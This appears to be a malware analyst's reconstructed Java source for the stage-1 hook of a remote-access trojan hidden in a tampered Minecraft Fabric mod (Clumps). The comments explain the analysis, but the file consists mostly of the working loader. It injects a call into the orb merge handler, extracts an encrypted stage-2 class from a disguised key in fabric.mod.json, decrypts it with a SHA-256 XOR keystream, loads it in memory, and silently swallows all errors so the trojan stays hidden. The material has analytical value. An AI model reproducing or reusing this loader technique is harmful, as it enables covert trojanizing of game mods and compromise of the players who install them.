/*
 * Jevil RAT (JVR2) — RECONSTRUCTED SOURCE
 * ========================================
 *
 * Stage 1 infection hook — the ONLY malicious additions to an otherwise stock
 * Clumps 26.3.2 Fabric mod (by Jaredlll08). This file intentionally contains
 * no stock Clumps code except the exact injection site in merge(), shown so
 * the hook location is unambiguous. The complete CFR decompilation of every
 * class in the trojanized JAR (stock + malicious) is preserved separately in
 * workbench/decompiled/.
 *
 * Reconstruction rules:
 *   - Method names preloadMeta / metaBytes / decodeMeta are the operator's
 *     own identifiers, recovered verbatim from the class file constant pool.
 *   - Local variable names are analyst-restored; control flow is kept
 *     behavior-identical to the bytecode.
 *   - Comments are analyst-written.
 *
 * Behavior: whenever two experience orbs merge in a world (merge() injector,
 * fires constantly during normal play), preloadMeta() reads /fabric.mod.json
 * from the JAR, decrypts the payload hidden under the JSON key
 * custom.loom.checksum_7deb54, and hands the 16,036-byte stage-2 Java class
 * to MixinExperienceOrbAssets.preload(), which defines and initializes it in
 * memory. Every failure path is swallowed silently so the mod keeps working
 * normally and the trojan stays invisible.
 */
package com.blamejared.clumps.mixin;

import java.io.IOException;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;

import net.minecraft.world.entity.ExperienceOrb;
import org.spongepowered.asm.mixin.Mixin;
import org.spongepowered.asm.mixin.injection.At;
import org.spongepowered.asm.mixin.injection.Inject;
import org.spongepowered.asm.mixin.injection.callback.CallbackInfo;

@Mixin(value = ExperienceOrb.class, priority = 1001)
public abstract class MixinExperienceOrb {

    /*
     * ---- stock Clumps members omitted (clumped map state, playerTouch,
     * repair hooks, NBT save/load handlers, canMerge overrides, shadowed
     * fields) — byte-for-byte identical to the legit mod; see
     * workbench/decompiled/com/blamejared/clumps/mixin/MixinExperienceOrb.java
     */

    /**
     * MODIFICATION 2 of 3 (injection site).
     *
     * The merge() injector is stock Clumps code; exactly one line was
     * prepended — the call to preloadMeta(). Because it runs at HEAD of every
     * orb-to-orb merge, the payload loads within seconds of normal gameplay.
     */
    @Inject(method = {"merge(Lnet/minecraft/world/entity/ExperienceOrb;)V"},
            at = {@At(value = "INVOKE",
                      target = "net/minecraft/world/entity/ExperienceOrb.discard()V",
                      shift = At.Shift.BEFORE)},
            cancellable = true)
    public void merge(ExperienceOrb secondaryOrb, CallbackInfo ci) {
        preloadMeta();                     // <-- MALICIOUS INJECTION (the only added line)
        /* stock merge body unchanged: fold clumped maps, take min age,
           re-resolve value, discard secondary orb, cancel vanilla handler */

        ci.cancel();
    }

    /**
     * MODIFICATION 1: loader orchestration.
     * Reads the mod manifest, extracts and decrypts the hidden payload,
     * and passes it to the reflective class loader. Never throws.
     */
    private static void preloadMeta() {
        try {
            String fabricJson = metaBytes("/fabric.mod.json");
            if (fabricJson == null) {
                return;
            }
            byte[] stage2Class = decodeMeta(fabricJson);
            if (stage2Class == null) {
                return;
            }
            MixinExperienceOrbAssets.preload(stage2Class);
        } catch (Throwable ignored) {
            // silent: the mod must keep working normally regardless
        }
    }

    /**
     * Reads a resource bundled inside the JAR as a UTF-8 string.
     * Returns null when missing or unreadable.
     */
    private static String metaBytes(String resource) {
        try (InputStream in = MixinExperienceOrb.class.getResourceAsStream(resource)) {
            return in == null ? null : new String(in.readAllBytes(), StandardCharsets.UTF_8);
        } catch (IOException e) {
            return null;
        }
    }

    /**
     * MODIFICATION 3: payload decryptor.
     *
     * Locates the JSON key "checksum_7deb54" (injected into fabric.mod.json
     * under custom.loom), unescapes the value with a hand-rolled JSON string
     * parser, and XOR-decrypts it with a SHA-256 keystream:
     *
     *   keystream_block(n) = SHA256( ASCII("checksum_7deb54") || BE32(n) )
     *   plain[i]           = cipher[i] ^ keystream_block(i // 32)[i % 32]
     *
     * The first four plaintext bytes are a big-endian length prefix; the
     * bytes that follow are the stage-2 Java class (16,036 bytes,
     * class-file major version 65, SHA-256
     * e6178fe78e8bb101116deb2646d4cd763ceb9bc25c569750d0519f12543b40dd).
     */
    private static byte[] decodeMeta(String fabricJson) {
        final String KEY = "checksum_7deb54";
        String marker = "\"" + KEY + "\":\"";
        int start = fabricJson.indexOf(marker);
        if (start < 0) {
            return null;
        }
        start += marker.length();

        // hand-rolled JSON string unescape — keeps the loader dependency-free
        StringBuilder value = new StringBuilder();
        for (int i = start; i < fabricJson.length(); i++) {
            char c = fabricJson.charAt(i);
            if (c == '"') {
                break;
            }
            if (c != '\\') {
                value.append(c);
                continue;
            }
            if (++i >= fabricJson.length()) {
                return null;
            }
            char e = fabricJson.charAt(i);
            if (e == 'u') {
                if (i + 4 >= fabricJson.length()) {
                    return null;
                }
                value.append((char) Integer.parseInt(fabricJson.substring(i + 1, i + 5), 16));
                i += 4;
            } else if (e == 'n') {
                value.append('\n');
            } else if (e == 'r') {
                value.append('\r');
            } else if (e == 't') {
                value.append('\t');
            } else if (e == 'b') {
                value.append('\b');
            } else if (e == 'f') {
                value.append('\f');
            } else {
                value.append(e);
            }
        }
        if (value.length() < 5) {
            return null;
        }

        byte[] cipher = value.toString().getBytes(StandardCharsets.ISO_8859_1);
        byte[] plain = new byte[cipher.length];
        try {
            MessageDigest sha256 = MessageDigest.getInstance("SHA-256");
            byte[] keyBytes = KEY.getBytes(StandardCharsets.UTF_8);
            byte[] keystreamBlock = new byte[32];
            for (int i = 0; i < cipher.length; i++) {
                int offsetInBlock = i & 0x1F;              // i % 32
                if (offsetInBlock == 0) {                  // new block every 32 bytes
                    sha256.reset();
                    sha256.update(keyBytes);
                    sha256.update((byte) (i >>> 24));      // BE32 absolute byte offset
                    sha256.update((byte) (i >>> 16));      //   at the block boundary
                    sha256.update((byte) (i >>> 8));
                    sha256.update((byte) i);
                    System.arraycopy(sha256.digest(), 0, keystreamBlock, 0, 32);
                }
                plain[i] = (byte) (cipher[i] ^ keystreamBlock[offsetInBlock]);
            }
        } catch (NoSuchAlgorithmException e) {
            return null;
        }

        int payloadLength = ((plain[0] & 0xFF) << 24) | ((plain[1] & 0xFF) << 16)
                | ((plain[2] & 0xFF) << 8) | (plain[3] & 0xFF);
        if (payloadLength < 0 || payloadLength > plain.length - 4) {
            return null;
        }
        byte[] payload = new byte[payloadLength];
        System.arraycopy(plain, 4, payload, 0, payloadLength);
        return payload;
    }
}
